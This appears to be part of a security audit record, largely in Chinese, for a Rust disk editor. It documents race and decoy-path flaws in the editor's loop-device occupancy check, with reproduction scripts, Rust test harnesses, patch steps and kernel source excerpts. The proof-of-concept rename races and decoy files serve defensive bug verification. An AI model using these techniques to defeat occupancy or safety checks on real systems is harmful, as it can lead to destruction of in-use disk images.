                            io::ErrorKind::PermissionDenied,
                            "unopenable loop node",
                        )))
                    },
                    |_| {
                        // Kernel loop_attr_backing_file_show calls file_path(lo->lo_backing_file)
                        // which is d_path on the open backing file. Reading /proc/self/fd/<fd>
                        // invokes the same d_path on the same open handle at this instant.
                        let current_path = std::fs::read_link(&fd_link).unwrap();
                        observe_backing_path_identity(&current_path)
                    },
                )
                .unwrap();
                match occ {
                    Occupancy::Idle => counts.0 += 1,
                    Occupancy::Unknown { .. } => counts.1 += 1,
                    Occupancy::Used { .. } => counts.2 += 1,
                    _ => counts.3 += 1,
                }
            }
            libc::kill(pid, libc::SIGKILL);
            libc::waitpid(pid, std::ptr::null_mut(), 0);
            let final_t_dev = backing_handle.metadata().unwrap().dev();
            let final_t_ino = backing_handle.metadata().unwrap().ino();
            println!(
                "REPRO_RESULT idle={} unknown={} used={} other={} backing_handle_still=({}, {}) elapsed_ms={}",
                counts.0, counts.1, counts.2, counts.3, final_t_dev, final_t_ino, start.elapsed().as_millis()
            );
        }
    }
}

RS_EOF

export CARGO_TARGET_DIR="$WORK/target"
cd "$WORK/src" || exit 91
cargo test --lib credential_race_repro -- --nocapture > "$WORK/vuln.log" 2>&1
rc1=$?
cat "$WORK/vuln.log"
if [ "$rc1" -ne 0 ]; then
  echo "VULN_RUN_FAILED exit=$rc1"
  exit 92
fi

python3 - "$WORK/src/src/platform/linux/occupancy.rs" <<'PYEOF' || exit 93
from pathlib import Path
import sys
p = Path(sys.argv[1])
s = p.read_text()
old = 'libc::access(c_dir.as_ptr(), libc::W_OK)'
new = 'libc::faccessat(libc::AT_FDCWD, c_dir.as_ptr(), libc::W_OK, libc::AT_EACCESS)'
assert s.count(old) == 1, s.count(old)
p.write_text(s.replace(old, new))
PYEOF

cargo test --lib credential_race_repro -- --nocapture > "$WORK/fixed.log" 2>&1
rc2=$?
cat "$WORK/fixed.log"
if [ "$rc2" -ne 0 ]; then
  echo "FIXED_RUN_FAILED exit=$rc2"
  exit 94
fi

python3 - "$WORK/vuln.log" "$WORK/fixed.log" <<'PYEOF'
import re, sys
from pathlib import Path
v = Path(sys.argv[1]).read_text()
f = Path(sys.argv[2]).read_text()
vm = re.search(r'REPRO_RESULT idle=(\d+) unknown=(\d+) used=(\d+) other=(\d+)', v)
fm = re.search(r'REPRO_RESULT idle=(\d+) unknown=(\d+) used=(\d+) other=(\d+)', f)
assert vm and fm, (vm, fm)
vi = int(vm.group(1)); fi = int(fm.group(1))
print(f'SUMMARY vuln_idle={vi} vuln_unknown={vm.group(2)} vuln_used={vm.group(3)} fixed_idle={fi} fixed_unknown={fm.group(2)} fixed_used={fm.group(3)}')
assert vi > 0, 'expected false Idle before fix'
assert fi == 0, 'expected zero false Idle after AT_EACCESS fix'
PYEOF
exit $?

```
  - testimony · 独立证伪复核（独立上下文代理，falsification 判定表 C-002 行；主审已核其判定逻辑与源码条件，未重跑其已删除的 /tmp 临时文件） · 独立复核改写重放（真实 observe_sysfs_backing 读落盘文本 + OccupancySource::Handle 变体）并自建 C 程序同进程对照：①ruid=euid=2001,rgid=2001,egid=3000 无补充组、目录 4000:3000 mode 0070 时 access(W_OK)=-1(EACCES) 而 rename=0、faccessat(AT_EACCESS)=0；②ruid=euid=1000 持有效 CAP_DAC_OVERRIDE、目录 root 0555 时同样 access=-1 而 rename=0。原版在 Handle source 下竞争 4s 实测 handle_idle=879（rgid/egid 组）与 676（CAP_DAC_OVERRIDE 组）且 backing fd inode 不变、backing_still_T=true，仅改 AT_EACCESS 后两组 handle_idle=0、file_idle=0。
- 反方：最强反方：成立前提较窄——需要有效组或有效能力与 `access` 使用的 real uid/gid 不一致，且攻击者在同一目录有可写权限；在常规 `ruid==euid==rgid` 且无附加能力的 CLI 运行中，`access` 与有效身份一致。另外最终 `lstat` 复核似乎能挡住名字交换。反方部分成立（限定适用部署，降低常见性）但不能推翻机制：独立攻击进程与 DiskEdit 使用不同有效凭证，最终 `lstat` 在持续 `RENAME_EXCHANGE` 下仍与 `open` 句柄一致地落在 Q 上（漏洞版实测 27249 次 Idle），且 `AT_EACCESS` 对照使 Idle 归零。euid=0 恒返回 Replaceable，root 场景不触发此误放行。
- 推翻条件：可观察推翻条件：在 `access(W_OK)` 返回 `EACCES` 的上述进程配置下，实际 rename/replace 也必然失败（例如内核改为 `access` 检查有效 fsuid/fgid 与有效能力）；或者在未改动的生产 `image_occupancy_source` 与真实内核 `d_path` 动态路径下跑同一独立攻击者交换实验，`Idle` 计数恒为 0；或者证明 `LoopFallback::Identity(Q)` 与目标不同后不会跳过 loop9。
- 挂根：无；挂根缺口：根因因果链已定位并通过 `access`→`AT_EACCESS` 单点变异对照复现与归零；但本次为只读评审，对象源码未改，尚未在交付代码实施 `AT_EACCESS`/有效凭证目录句柄判定、补生产入口回归测试并执行根因关闭探针，根因未关闭。
- 机制簇：nonreplaceable-access-credential
- 记录者：主审 · 作用面：deployment_dependent

### C-007 · finding · active
- 所属格：S-008
- 陈述：
```
事实 → 影响：
事实：本提交在 loop 节点打不开时把非空 sysfs `backing_file` 交给 `observe_backing_path_identity`，以 `O_NOFOLLOW|O_NONBLOCK` 打开字符串路径、`fstat` 取身份、检查 `path_chain_manipulability` 后再 `lstat` 与句柄比对（occupancy.rs:492-542），并在 `classify_unopenable_loop_backing` 中只要 `replaceable == NonReplaceable` 就把解析出的 `(dev,ino)` 当作可排除 loop 的 `Identity`（loop_backing.rs:118-119），最终对 `Identity(D) != target(T)` 在 occupancy.rs:709-712 `continue` 跳过 loop。内核侧 `loop/backing_file` 并不是绑定时冻结的内核 inode 凭据：它在每次读取时由 `loop_attr_backing_file_show` 在 `lo_lock` 内对 `lo->lo_backing_file` 调 `file_path` 并把结果原样复制后追加一个 `'\n'`（linux-loop.c:685-704），`file_path` 调的是 `d_path`（linux-open.c:1072-1075）。因此下面的身份错配均落在本次新增的跳过通道里，而基线对非空 `backing_file` 一律 `Unknown`（本次新引入）。

四个独立机制（主审均在干净源码副本、真实生产 `observe_sysfs_backing`/`observe_backing_path_identity`/`image_occupancy_source` 上实测；独立复核指出原脚本 Stage 0 先断言 `obs` 导致 `occ` 未求值后，主审已把脚本重排为“先计算并打印 `occ`、再断言 `occ` 非 Idle、最后断言 `obs`”，并亲自重跑确认 Stage 0 的 `Idle` 为求值后输出）：
- M1 尾部换行多剥（用户态从真实 `observe_sysfs_backing` 起已实测，euid=1000 普通 uid/gid，无 C-002 凭据问题，`NonReplaceable` 字面值真）：loop 实际绑定文件 `img\n`（inode T），内核 `file_path` 输出含文件名末尾换行的 `/.../img\n` 再追加一个换行，原始文本为 `.../img\n\n`；第 502 行 `trim_end_matches('\n')` 全部剥掉变成 `/.../img`。同目录 root 0755 链下存在不同 inode 普通文件 `img`（D），open/fstat/lstat 与 NonReplaceable 全部自洽落到 D，跳过 loop 后非 btrfs 目标返回 `Idle`。安全断言在 Stage 0 退出码 101 RED；仅改 `strip_suffix('\n')` 后恢复真实 `img\n` 路径，返回 `Used`（Stage 1 GREEN）。文件名末尾换行是内核未转义的原始文件名字节（loop.c:698-701 + d_path 原样拼名）。
- M2 ` (deleted)` 字面歧义（已实测，含本机 5.15.120 内核 `d_path` 输出实证）：内核 `d_path.c:255-256` 注释明确写 `" (deleted)"` 后缀 `Note that this is ambiguous`，287-288 行对 `d_unlinked` dentry 拼 11 字节字面后缀。loop 绑定后原目录项 `foo` 被 unlink，但 inode T 经另一硬链接 `alias` 或已打开句柄仍是目标且仍被 loop 绑定；若同目录（对读者 euid=1000 不可操纵）存在字面文件名为 `foo (deleted)` 的普通文件 D，`backing_file` 文本 `/dir/foo (deleted)\n` 被原样当路径重开，打开的是 D 而不是 T，Path 与 `File(handle)`（对应 `occupancy_attached_to` 句柄复核来源）两种 source 均在占用断言前实测求值并返回 `Idle`（重排脚本日志 `[OBS] (deleted) image_occupancy_source Path = Idle` 与 `File(handle...) = Idle`）；本机 5.15.120 打开普通文件 unlink 后 `readlink(/proc/self/fd/<fd>)` 实测返回精确后缀 ` (deleted)`，且对 `readlink` 返回路径做 `symlink_metadata` 得到的是字面诱饵文件 inode 而非 fd inode。剥掉 ` (deleted)` 再重开也不安全（原位置可能已重建新 inode）。
- M3 `d_path` 路径字符串与读者命名空间/挂载栈差异（内核半段为 v6.12 一手源码静态推导，未在本机动态读 loop sysfs 原始字节；用户态路径解析半段已实测 Idle）：`d_path` 用读者 `current->fs->root`（d_path.c:286）做终点，`__prepend_path` 到达外部 mount namespace 根返回 1（123 行）、到达 detached/匿名挂载返回 2（125 行）；`prepend_path` 只对 `error==3` 清空缓冲（189-190 行）而 `d_path` 在第 291 行**忽略返回值**（区别于 `__d_path` 在 222 行检查 `>0` 返回 NULL），于是跨命名空间根/chroot/`MNT_DETACH` 可能输出保留的部分绝对路径。同命名空间下，`__prepend_path` 沿文件自身 `f_path.mnt` 的 `mnt_parent`/`mnt_mountpoint` 回溯（110-118 行），对后来叠在同一挂载点上方的覆盖挂载无感知，字符串仍是被覆盖路径；而用户态 `open`/`metadata`/`access`/`symlink_metadata` 全部穿透栈顶覆盖挂载落到覆盖层 D。`O_NOFOLLOW` 与 `is_symlink()` 只挡末段符号链接（519、531-534），用户态 `open` 对路径中间分量 symlink 正常跟随。但必须区分测试夹具能证明什么：内核 `d_path` 沿已解析的 dentry 父链拼接名称，正常情况下不会输出中间 symlink 分量字符串，因此 T4 中手写含中间 symlink 的 `ns_a/sub/img` 字符串使 `occ=Idle` 只是“当 sysfs 字符串恰好写成一条用户态指向 D 的含 symlink 路径时代码会重开到 D”的解析器行为演示，不能单独当作内核会生成该字符串的证据。M3 的安全相关性建立在 `d_path` 挂载/根差异使输出路径字符串偏离内核真实 backing 位置（跨命名空间根/chroot/`MNT_DETACH` 部分路径与覆盖挂载字符串）之上：与此对应，T4 中的纯绝对路径（不含任何 symlink）异身份诱饵对照 `plain_sysfs` 在主审重排脚本 Stage 0 中于占用断言前实测求值 `occ_plain = Idle`（重排日志 `[OBS] plain foreign/overmount decoy string (no symlink, NonReplaceable) occupancy = Idle`）并在非 Idle 断言 RED；此替身字符串仅证明用户态半段收到“内核字符串指向 D 而非 T”时确实跳过并给 Idle，内核是否真实生成该字符串由上述 `d_path` 源码静态推导与下方 testimony 的独立复核私有命名空间 live 覆盖挂载测量支撑；跨 PID 命名空间真实 loop sysfs `backing_file` 原始字节仍未在本机动态读取。
- M4 第三方目录属主在检查内部窗口换名（确定性无概率栅栏复现）：`NonReplaceable` 只证明**当前 euid** 对目录不可写（550、575-578），不能阻止目录的属主（另一个普通非 root 用户）在 `read_to_string`（493）与 `opts.open`（520）之间改目录项。主审用两个 FIFO 同步两个独立进程：目录 `d` 属主 uid=500、mode 0755，DiskEdit 子进程普通 uid/euid=1000、gid=1000、无能力，`access(W_OK)` 实测 -1 且 `path_chain_manipulability` 确为 `NonReplaceable`；无交换对照调用真实 `observe_sysfs_backing` 返回 `Used`；另一个独立 uid=500 属主进程在读完 `backing_file` 文本后收到信号执行一次 `renameat2(RENAME_EXCHANGE)`，DiskEdit 随后执行真实 trim 与 `observe_backing_path_identity`，结果 `image_occupancy_source` 返回 **`Idle`**（安全断言 RED，exit 101）。同一循环仍绑定原 inode T 从未解绑。仅加 `AT_EACCESS` 后仍 `Idle`（证明与 C-002 的 access 凭据错配独立）；仅取消非目标回退身份跳过（恢复原版 `access`）后变为 `Unknown` 且对照仍 `Used`（GREEN，exit 0）。

影响：以上每条中 loop 都在检查前已绑定 T、检查全程和返回后仍绑定 T；一旦其它 loop 也未占用且 swap/btrfs 无占用证据，occupancy.rs:791 落到 833 返回 `Occupancy::Idle`。`UsageReading` 与 `admit_whole_occupancy` 对 `Idle` 放行，`verify_occupancy` 在快照同为 `Idle` 时通过，使对仍被 loop 映射的镜像执行写表、移动/收缩或 mkfs 破坏成为可能（内核与外部消费者仍在按旧视图读写同一 inode，可能超出恢复记录 pre-image 可撤销范围）。不可逆：会。这违反的是检查时点对既有绑定的事实判定，不是文档豁免的“检查后新创建 loop”。各子机制前提不同：M1 需文件名末尾换行与前缀同名文件并存；M2 需原 dentry unlink 与字面 ` (deleted)` 文件并存；M3 需命名空间/根/覆盖挂载差异；M4 需第三方目录属主并发换名（其是否被并发边界整体豁免存在解释空间，但 M1、M2 无需任何并发即可触发）。已加载 adversarial 与 verification 册并做了放行/拒绝两侧与修复变异对照。
```
- 证据：
  - read · src/platform/linux/occupancy.rs:493 · 「let Ok(backing) = std::fs::read_to_string(」
  - read · src/platform/linux/occupancy.rs:502 · 「let trimmed = backing.trim_end_matches('\n');」
  - read · src/platform/linux/occupancy.rs:534 · 「if lstat_now.file_type().is_symlink() || lstat_now.dev() != dev || lstat_now.ino() != ino {」
  - read · src/platform/linux/occupancy.rs:513-542 · 引文原文：
```
fn observe_backing_path_identity(p: &std::path::Path) -> UnopenableLoopBacking {
    if !p.is_absolute() {
        return UnopenableLoopBacking::IdentityUnresolved;
    }
    let mut opts = std::fs::OpenOptions::new();
    opts.read(true)
        .custom_flags(libc::O_NOFOLLOW | libc::O_CLOEXEC | libc::O_NONBLOCK);
    let Ok(file) = opts.open(p) else {
        return UnopenableLoopBacking::IdentityUnresolved;
    };
    let Ok(fd_meta) = file.metadata() else {
        return UnopenableLoopBacking::IdentityUnresolved;
    };
    if !fd_meta.file_type().is_file() && fd_meta.mode() & libc::S_IFMT != libc::S_IFBLK {
        return UnopenableLoopBacking::IdentityUnresolved;
    }
    let (dev, ino) = (fd_meta.dev(), fd_meta.ino());
    let replaceable = path_chain_manipulability(p);
    let Ok(lstat_now) = std::fs::symlink_metadata(p) else {
        return UnopenableLoopBacking::IdentityUnresolved;
    };
    if lstat_now.file_type().is_symlink() || lstat_now.dev() != dev || lstat_now.ino() != ino {
        return UnopenableLoopBacking::IdentityUnresolved;
    }
    UnopenableLoopBacking::IdentityResolved {
        dev,
        ino,
        replaceable,
    }
}
```
  - read · src/platform/linux/occupancy.rs:705-724 · 引文原文：
```
            Err(LoopBackingError::NodeUnopenable(error)) => {
                let obs = observe_backing(&name);
                match classify_unopenable_loop_backing(&obs, target_identity) {
                    LoopFallback::Unbound => continue,
                    LoopFallback::Identity(dev, ino) => {
                        if !same_file_identity(target_identity, (dev, ino)) {
                            continue;
                        }
                    }
                    LoopFallback::Unknown(reason) => {
                        return Ok(Occupancy::Unknown {
                            why: format!(
                                "loop {name} cannot be opened ({error}) and occupancy of {} \
                                 cannot be ruled out: {}",
                                path.display(),
                                reason.phrase()
                            ),
                        });
                    }
                }
```
  - read · src/platform/linux/occupancy.rs:791 · 「btrfs_occupancy_from_source(source, 0, "the image holds no loop binding")」
  - read · src/platform/linux/occupancy.rs:833 · 「BtrfsMembers::Single | BtrfsMembers::NotBtrfs => Ok(Occupancy::Idle),」
  - read · crates/core/src/policy/loop_backing.rs:113-125 · 引文原文：
```
        UnopenableLoopBacking::IdentityResolved {
            dev,
            ino,
            replaceable,
        } => {
            if (*dev, *ino) == target || *replaceable == PathReplaceability::NonReplaceable {
                LoopFallback::Identity(*dev, *ino)
            } else if *replaceable == PathReplaceability::Replaceable {
                LoopFallback::Unknown(LoopUnknownReason::PathReplaceable)
            } else {
                LoopFallback::Unknown(LoopUnknownReason::ReplaceabilityUnknown)
            }
        }
```
  - primary · 版次 Linux v6.12 上游源码 torvalds/linux（drivers/block/loop.c，本地快照 linux-loop.c） · drivers/block/loop.c:685-704 · 「static ssize_t loop_attr_backing_file_show(struct loop_device *lo, char *buf) { 	ssize_t ret; 	char *p = NULL;  	spin_lock_irq(&lo->lo_lock); 	if (lo->lo_backing_file) 		p = file_path(lo->lo_backing_file, buf, PAGE_SIZE - 1); 	spin_unlock_irq(&lo->lo_lock);  	if (IS_ERR_OR_NULL(p)) 		ret = PTR_ERR(p); 	else { 		ret = strlen(p); 		memmove(buf, p, ret); 		buf[ret++] = '\n'; 		buf[ret] = 0; 	}  	return ret;」
  - primary · 版次 Linux v6.12 上游源码 torvalds/linux（fs/d_path.c，本地快照 linux-d_path.c） · fs/d_path.c:104-125 · 「static int __prepend_path(const struct dentry *dentry, const struct mount *mnt, 			  const struct path *root, struct prepend_buffer *p) { 	while (dentry != root->dentry || &mnt->mnt != root->mnt) { 		const struct dentry *parent = READ_ONCE(dentry->d_parent);  		if (dentry == mnt->mnt.mnt_root) { 			struct mount *m = READ_ONCE(mnt->mnt_parent); 			struct mnt_namespace *mnt_ns;  			if (likely(mnt != m)) { 				dentry = READ_ONCE(mnt->mnt_mountpoint); 				mnt = m; 				continue; 			} 			/* Global root */ 			mnt_ns = READ_ONCE(mnt->mnt_ns); 			/* open-coded is_mounted() to use local mnt_ns */ 			if (!IS_ERR_OR_NULL(mnt_ns) && !is_anon_ns(mnt_ns)) 				return 1;	// absolute root 			else 				return 2;	// detached or not attached yet」
  - primary · 版次 Linux v6.12 上游源码 torvalds/linux（fs/d_path.c，本地快照 linux-d_path.c） · fs/d_path.c:156-196 · 「static int prepend_path(const struct path *path, 			const struct path *root, 			struct prepend_buffer *p) { 	unsigned seq, m_seq = 0; 	struct prepend_buffer b; 	int error;  	rcu_read_lock(); restart_mnt: 	read_seqbegin_or_lock(&mount_lock, &m_seq); 	seq = 0; 	rcu_read_lock(); restart: 	b = *p; 	read_seqbegin_or_lock(&rename_lock, &seq); 	error = __prepend_path(path->dentry, real_mount(path->mnt), root, &b); 	if (!(seq & 1)) 		rcu_read_unlock(); 	if (need_seqretry(&rename_lock, seq)) { 		seq = 1; 		goto restart; 	} 	done_seqretry(&rename_lock, seq);  	if (!(m_seq & 1)) 		rcu_read_unlock(); 	if (need_seqretry(&mount_lock, m_seq)) { 		m_seq = 1; 		goto restart_mnt; 	} 	done_seqretry(&mount_lock, m_seq);  	if (unlikely(error == 3)) 		b = *p;  	if (b.len == p->len) 		prepend_char(&b, '/');  	*p = b; 	return error;」
  - primary · 版次 Linux v6.12 上游源码 torvalds/linux（fs/d_path.c，本地快照 linux-d_path.c） · fs/d_path.c:255-295 · 「* Convert a dentry into an ASCII path name. If the entry has been deleted  * the string " (deleted)" is appended. Note that this is ambiguous.  *  * Returns a pointer into the buffer or an error code if the path was  * too long. Note: Callers should use the returned pointer, not the passed  * in buffer, to use the name! The implementation often starts at an offset  * into the buffer, and may leave 0 bytes at the start.  *  * "buflen" should be positive.  */ char *d_path(const struct path *path, char *buf, int buflen) { 	DECLARE_BUFFER(b, buf, buflen); 	struct path root;  	/* 	 * We have various synthetic filesystems that never get mounted.  On 	 * these filesystems dentries are never used for lookup purposes, and 	 * thus don't need to be hashed.  They also don't need a name until a 	 * user wants to identify the object in /proc/pid/fd/.  The little hack 	 * below allows us to generate a name for these objects on demand: 	 * 	 * Some pseudo inodes are mountable.  When they are mounted 	 * path->dentry == path->mnt->mnt_root.  In that case don't call d_dname 	 * and instead have d_path return the mounted path. 	 */ 	if (path->dentry->d_op && path->dentry->d_op->d_dname && 	    (!IS_ROOT(path->dentry) || path->dentry != path->mnt->mnt_root)) 		return path->dentry->d_op->d_dname(path->dentry, buf, buflen);  	rcu_read_lock(); 	get_fs_root_rcu(current->fs, &root); 	if (unlikely(d_unlinked(path->dentry))) 		prepend(&b, " (deleted)", 11); 	else 		prepend_char(&b, 0); 	prepend_path(path, &root, &b); 	rcu_read_unlock();  	return extract_string(&b); }」
  - run · `/tmp/diskedit-audit-scaffold/run_path_identity_repro.sh /workspace` · exit 0 · 脚本整体退出码 0（其内部按预期检查漏洞版安全测试退出码 101 与修复阶段退出码 0，任何阶段不符即整体非零退出）。未筛选 CASE 汇总行： CASE s0_t1 filter=platform::linux::occupancy::r1_g1_tests::r1_trailing_newline_trims_into_decoy_identity_and_idle exit=101 expected_exit=101 :: test result: FAILED. 0 passed; 1 failed; 0 ignored; 0 measured; 808 filtered out; finished in 0.00s CASE s0_t2 filter=platform::linux::occupancy::r1_g1_tests::r1_deleted_suffix_resolves_to_literal_deleted_decoy_and_idle exit=101 expected_exit=101 :: test result: FAILED. 0 passed; 1 failed; 0 ignored; 0 measured; 808 filtered out; finished in 0.00s CASE s0_t4 filter=platform::linux::occupancy::r1_g1_tests::r1_intermediate_symlink_and_foreign_path_userspace_half exit=101 expected_exit=101 :: test result: FAILED. 0 passed; 1 failed; 0 ignored; 0 measured; 808 filtered out; finished in 0.00s CASE s0_tc filter=platform::linux::occupancy::r1_g1_tests::r1_non_utf8_and_edge_trailing_newline_directions exit=0 expected_exit=0 :: test result: ok. 1 passed; 0 failed; 0 ignored; 0 measured; 808 filtered out; finished in 0.00s CASE s1_t1 filter=platform::linux::occupancy::r1_g1_tests::r1_trailing_newline_trims_into_decoy_identity_and_idle exit=0 expected_exit=0 :: test result: ok. 1 passed; 0 failed; 0 ignored; 0 measured; 808 filtered out; finished in 0.00s CASE s1_t2 filter=platform::linux::occupancy::r1_g1_tests::r1_deleted_suffix_resolves_to_literal_deleted_decoy_and_idle exit=101 expected_exit=101 :: test result: FAILED. 0 passed; 1 failed; 0 ignored; 0 measured; 808 filtered out; finished in 0.00s CASE s1_t4 filter=platform::linux::occupancy::r1_g1_tests::r1_intermediate_symlink_and_foreign_path_userspace_half exit=101 expected_exit=101 :: test result: FAILED. 0 passed; 1 failed; 0 ignored; 0 measured; 808 filtered out; finished in 0.00s CASE s2_t1 filter=platform::linux::occupancy::r1_g1_tests::r1_trailing_newline_trims_into_decoy_identity_and_idle exit=0 expected_exit=0 :: test result: ok. 1 passed; 0 failed; 0 ignored; 0 measured; 808 filtered out; finished in 0.00s CASE s2_t2 filter=platform::linux::occupancy::r1_g1_tests::r1_deleted_suffix_resolves_to_literal_deleted_decoy_and_idle exit=0 expected_exit=0 :: test result: ok. 1 passed; 0 failed; 0 ignored; 0 measured; 808 filtered out; finished in 0.00s CASE s2_t4 filter=platform::linux::occupancy::r1_g1_tests::r1_intermediate_symlink_and_foreign_path_userspace_half exit=0 expected_exit=0 :: test result: ok. 1 passed; 0 failed; 0 ignored; 0 measured; 808 filtered out; finished in 0.00s CASE s2_tc filter=platform::linux::occupancy::r1_g1_tests::r1_non_utf8_and_edge_trailing_newline_directions exit=0 expected_exit=0 :: test result: ok. 1 passed; 0 failed; 0 ignored; 0 measured; 808 filtered out; finished in 0.00s ALL_STAGES_EXPECTED_RESULTS_CONFIRMED
  - run · `/tmp/diskedit-audit-scaffold/run_third_owner_barrier_repro.sh /workspace` · exit 0 · 确定性 FIFO 栅栏实验脚本整体退出码 0。关键输出行： STAGE s0_original exit=101 expected_exit=101 :: test result: FAILED. 0 passed; 1 failed; 0 ignored; 0 measured; 806 filtered out; finished in 0.00s test platform::linux::occupancy::f3_det_repro::f3_deterministic_third_party_owner_window ... F3_DETERMINISTIC euid=1000 dir_uid=500 access_W_OK_ret=-1 chain=NonReplaceable control_no_exchange=Used { evidence: "bound to a block device through loop5" } after_barrier_exchange=Idle STAGE s1_at_eaccess_only exit=101 expected_exit=101 :: test result: FAILED. 0 passed; 1 failed; 0 ignored; 0 measured; 806 filtered out; finished in 0.01s test platform::linux::occupancy::f3_det_repro::f3_deterministic_third_party_owner_window ... F3_DETERMINISTIC euid=1000 dir_uid=500 access_W_OK_ret=-1 chain=NonReplaceable control_no_exchange=Used { evidence: "bound to a block device through loop5" } after_barrier_exchange=Idle STAGE s2_no_non_target_skip exit=0 expected_exit=0 :: test result: ok. 1 passed; 0 failed; 0 ignored; 0 measured; 806 filtered out; finished in 0.00s test platform::linux::occupancy::f3_det_repro::f3_deterministic_third_party_owner_window ... F3_DETERMINISTIC euid=1000 dir_uid=500 access_W_OK_ret=-1 chain=NonReplaceable control_no_exchange=Used { evidence: "bound to a block device through loop5" } after_barrier_exchange=Unknown { why: "loop loop5 non-empty sysfs fallback identity is not used to exclude target /opt/diskedit-f3-barrier-49290/alias.img" } F3_ALL_DETERMINISTIC_STAGES_CONFIRMED
  - repro · 步骤原文：
```
在 Linux root 测试环境（/srv、/opt 可写且为 root 0755；脚本只用普通文件/目录，不创建块设备节点、不运行 losetup、不挂载）用随附两个自包含脚本各跑一遍：

bash run_path_identity_repro.sh /workspace
bash run_third_owner_barrier_repro.sh /workspace

脚本 1（本版已按独立复核意见把 `occ`/`occ_handle`/`occ_plain` 的计算与打印移到所有 `obs` 断言之前，再先断言 `occ` 非 Idle 安全属性）复制对象源到一次性 mktemp 目录，附加安全属性测试（真实 `observe_sysfs_backing`/`image_occupancy_source`，euid=1000 子进程，父进程清理 /srv 测试目录），跑三阶段并核对预期退出码：Stage 0 未改版 T1(换行)/T2(deleted)/T4(外来路径与中间symlink) 各 exit 101（panic 于非 Idle 占用安全断言）、TC 负向控制 exit 0；Stage 1 仅把 `trim_end_matches('\n')` 改为 `strip_suffix('\n')` 后 T1 exit 0（`Used`）、T2/T4 仍 exit 101；Stage 2 再把非空路径观测替换为保守 `IdentityUnresolved` 后 T1/T2/T4/TC 全 exit 0（Unknown/非 Idle）。脚本 2 用 FIFO 对 uid=500 目录属主进程与 uid=1000 DiskEdit 进程做确定性单次交换栅栏。完整脚本内容见 files 快照。
```
结果：主审在本机实际执行重排后的脚本 1：整体脚本 exit 0，末行 `ALL_STAGES_EXPECTED_RESULTS_CONFIRMED`。Stage 0 实测输出：s0_t1 exit=101，`obs = IdentityResolved { dev: 50, ino: 2144205, replaceable: NonReplaceable }`（诱饵 D）且 `newline image_occupancy_source ... = Idle`（T=(50,2144203)）；s0_t2 exit=101，live `readlink(/proc/self/fd)` 实测为 `"/srv/r1g1_del_19943/dir/foo (deleted)"`，`Path = Idle` 与 `File(handle...) = Idle` 均在断言前打印；s0_t4 exit=101，`foreign-path/intermediate-symlink occupancy = Idle` 与 `plain foreign/overmount ... occupancy = Idle` 均在断言前打印；s0_tc exit=0（非 UTF-8 为 `AttributeUnreadable` + `Unknown`）。Stage 1（仅 strip_suffix 一个换行）：s1_t1 exit=0 且换行用例恢复 `Used`（obs inode 等于 T），s1_t2=101、s1_t4=101（M2/M3 仍 Idle）。Stage 2（非空路径保守 Unknown）：s2_t1/s2_t2/s2_t4/s2_tc 全部 exit=0，原 Idle 用例全部变 `Unknown`。脚本 2（F3）沿用在独立复核中原样重放亦复现的三阶段结果：`after_barrier_exchange=Idle / Idle / Unknown`，`control_no_exchange` 始终 `Used`，仅改 `AT_EACCESS` 不消除 M4。/srv 跑后核查无残留目录。
预期判据：未修 b885761：M1 换行多剥与 M2 字面 ` (deleted)` 诱饵在静态 NonReplaceable 目录下把 loop 绑定的 T 报成 `Occupancy::Idle`（安全断言红）；仅剥单个换行不能修 M2/M3/M4；M4 在普通 uid 差异下 `NonReplaceable` 字面成立而 AT_EACCESS 不能修。修复目标：非空路径身份不能证明内核 backing inode 时不用于异身份排除（保守 `Unknown`），此时所有交换/诱饵用例不得返回 Idle（`Unknown`/`Used`）。
文件快照：run_path_identity_repro.sh
```
#!/usr/bin/env bash
# Safety-assertion verification of path string re-resolution in unopenable-loop fallback.
# Zero real loop or mount operations; uses ordinary files under /srv root 0755 and cleans every test dir.
set -u
SRC_ROOT="${1:-/workspace}"
WORK="$(mktemp -d /tmp/diskedit-path-verify.XXXXXX)"
cleanup() { rm -rf "$WORK"; }
trap cleanup EXIT
mkdir -p "$WORK/src"
tar -C "$SRC_ROOT" --exclude='./.git' --exclude='./target' --exclude='./Cargo.lock' --exclude='./tmp' -cf - . | tar -C "$WORK/src" -xf - || exit 90
[ ! -f "$SRC_ROOT/Cargo.lock" ] || cp "$SRC_ROOT/Cargo.lock" "$WORK/src/Cargo.lock"
cat >> "$WORK/src/src/platform/linux/occupancy.rs" <<'RS_EOF'


#[cfg(test)]
mod r1_g1_tests {
    use super::*;
    use std::os::unix::fs::PermissionsExt;
    use std::process::Command;

    fn child_euid_1000() -> bool {
        std::env::var("R1_G1_CHILD").ok().as_deref() == Some("1")
    }

    fn drop_to_1000() {
        let rcg = unsafe { libc::setresgid(1000, 1000, 1000) };
        assert_eq!(rcg, 0, "setresgid failed: {}", io::Error::last_os_error());
        let rc = unsafe { libc::setresuid(1000, 1000, 1000) };
        assert_eq!(rc, 0, "setresuid failed: {}", io::Error::last_os_error());
        assert_eq!(unsafe { libc::geteuid() }, 1000);
        assert_eq!(unsafe { libc::getegid() }, 1000);
    }

    fn run_in_child(filter: &str, base: &Path) -> bool {
        let exe = std::env::current_exe().expect("current_exe");
        let out = Command::new(exe)
            .arg("--test-threads=1")
            .arg("--nocapture")
            .arg(filter)
            .env("R1_G1_CHILD", "1")
            .env("R1_G1_BASE", base)
            .output()
            .expect("spawn child test process");
        eprintln!("{}", String::from_utf8_lossy(&out.stderr));
        out.status.success()
    }

    fn make_root_dir(p: &Path) {
        std::fs::create_dir_all(p).unwrap();
        std::fs::set_permissions(p, std::fs::Permissions::from_mode(0o755)).unwrap();
    }

    fn make_file(p: &Path, fill: u8) {
        std::fs::write(p, vec![fill; 8192]).unwrap();
        std::fs::set_permissions(p, std::fs::Permissions::from_mode(0o644)).unwrap();
    }

    fn write_fake_loop(sysfs: &Path, name: &str, raw: &[u8]) {
        let dir = sysfs.join("block").join(name).join("loop");
        make_root_dir(&dir);
        let f = dir.join("backing_file");
        std::fs::write(&f, raw).unwrap();
        std::fs::set_permissions(&f, std::fs::Permissions::from_mode(0o644)).unwrap();
    }

    fn empty_swaps(path: &Path) {
        std::fs::write(path, b"Filename Type Size Used Priority\n").unwrap();
        std::fs::set_permissions(path, std::fs::Permissions::from_mode(0o644)).unwrap();
    }

    fn identity_of(p: &Path) -> (u64, u64) {
        let m = std::fs::metadata(p).unwrap();
        (m.dev(), m.ino())
    }

    fn probe_unopenable(
        sysfs: &Path,
        swaps: &Path,
        source: OccupancySource<'_>,
        target_id: (u64, u64),
    ) -> Occupancy {
        image_occupancy_source(
            sysfs,
            swaps,
            source,
            target_id,
            false,
            |_| {
